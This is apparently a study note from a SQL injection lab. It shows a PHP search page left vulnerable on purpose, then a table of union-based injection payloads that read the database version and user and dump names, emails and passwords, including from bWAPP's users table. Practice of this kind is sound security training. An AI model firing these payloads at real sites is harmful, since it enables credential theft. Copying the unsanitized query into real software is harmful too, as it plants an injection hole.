# error-based-string-post.php

```bash
vim error-based-string-post.php
```

```php
<?php

// Include the database connection file which sets up the $connection variable
include("connection.php");

?>

<!DOCTYPE html>
<html>
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Error Based String</title>
</head>
<body>

<div style="margin-top:70px; font-size:23px; text-align:center;">
  <h1><span class="style4">Error based string</span></h1>
  <font size="3" color="#666666">

    <!-- Form to accept user ID input via POST -->
    <form action="error-based-string-post.php" method="POST">
      User ID Search: <input type="text" name="id" value="" /> <br />
      <input type="submit" name="submit" value="Search" />
    </form>

    <?php
    // Check if 'id' is set in the POST data
    if (isset($_POST['id'])) {
      // Get the 'id' value from POST (no validation/sanitization!)
      $id = $_POST['id'];

      // Construct the SQL query dynamically, enclosing input in single quotes
      $query = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";

      // Debug: Uncomment below to display the generated SQL query
      // echo $query . "</br>";

      // Execute the query on the MySQLi connection
      $result = mysqli_query($connection, $query);

      // If query fails, output detailed MySQL error and halt execution
      if (!$result) {
        die("Database Query Failed: " . print_r(mysqli_error($connection), true));
      }

      // Fetch the row data and output user ID and username in blue font
      while ($row = mysqli_fetch_assoc($result)) {
        echo '<font color="#0000ff">';
        echo 'Your ID: - ' . $row['id'] . "<br>";
        echo 'Your User Name: - ' . $row['name'];
        echo "</font>";
      }
    }
    ?>

  </font>
</div>

</body>
</html>
```

## The SQL injection test payloads :

| Payload | Purpose |
| :-- | :-- |
| `1'` | Basic termination of a string input. |
| `1' --` | Close string and comment out rest of the query. |
| `-1' --` | Use negative ID with comment to bypass checks. |
| `1' order by 1 --` | Test if order by 1 is valid (columns count test). |
| `1' order by 7 --` | Test for columns count - 7th column ordering. |
| `-1' union all select 1,2,3,4,5 --` | Union injection with dummy columns to check output. |
| `-1' union all select 1,database(),3,4,5 --` | Fetch current database name. |
| `-1' union all select current_user,database(),3,4,5 --` | Fetch current user and database. |
| `-1' union all select 1,@@version,3,4,5 --` | Fetch database version information. |
| `-1' union all select group_concat(name),group_concat(id),3,4,5 from users --` | Extract all names and IDs from users table. |
| `-1' union all select group_concat(login),group_concat(password),3,4,5 from bWAPP.users --+` | Extract login and password info from bWAPP users table. |
| `-1' union all select group_concat(name),group_concat(email),3,4,5 from users --` | Extract names and emails from users table. |

### How to Use These Payloads:

- The `'` character closes the string or input context in the SQL query.

- `--` comments out the rest of the query to avoid syntax errors.

- `order by` increment tests help determine the number of columns in the original query.

- `union all select` injections help retrieve data by combining attacker-controlled queries.

- `group_concat()` aggregates multiple rows into a single row result.

- System functions like `database()`, `current_user`, `@@version` reveal environment details helpful in crafting further attacks.


### Security Note

These payloads clearly illustrate typical attack vectors for performing error-based and union-based SQL injection attacks in vulnerable systems. Proper parameterization and input validation are critical to prevent these attacks.

## Related
- [[Error-based-Basic-Injection]] — concept behind this PoC
- [[Payloads-for-error-based-SQL-injection-to-extract-information]] — extraction payloads
- [[Different-forms-of-building-SQL-queries]] — vulnerable query patterns
- [[Burp-Suite]] — intercept POST parameters
- [[Sqlmap]] — automate exploitation
